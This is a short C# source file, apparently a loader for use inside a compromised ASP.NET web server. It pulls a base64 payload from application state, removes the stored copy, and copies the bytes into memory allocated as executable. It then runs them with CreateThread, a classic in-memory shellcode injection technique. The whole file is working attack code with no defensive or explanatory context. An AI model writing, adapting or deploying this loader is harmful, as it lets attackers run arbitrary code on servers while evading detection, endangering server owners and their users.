using System;
using System.Runtime.InteropServices;
using System.Web;

class R {
    [DllImport("kernel32")]
    static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p);

    [DllImport("kernel32")]
    static extern IntPtr CreateThread(IntPtr a, uint s, IntPtr start, IntPtr p, uint f, IntPtr t);

    static void Main() {
        var app = HttpContext.Current.Application;
        byte[] sc = Convert.FromBase64String((string)app["s"]);
        app.Remove("s");
        IntPtr m = VirtualAlloc(IntPtr.Zero, (uint)sc.Length, 0x3000, 0x40);
        Marshal.Copy(sc, 0, m, sc.Length);
        CreateThread(IntPtr.Zero, 0, m, IntPtr.Zero, 0, IntPtr.Zero);
    }
}
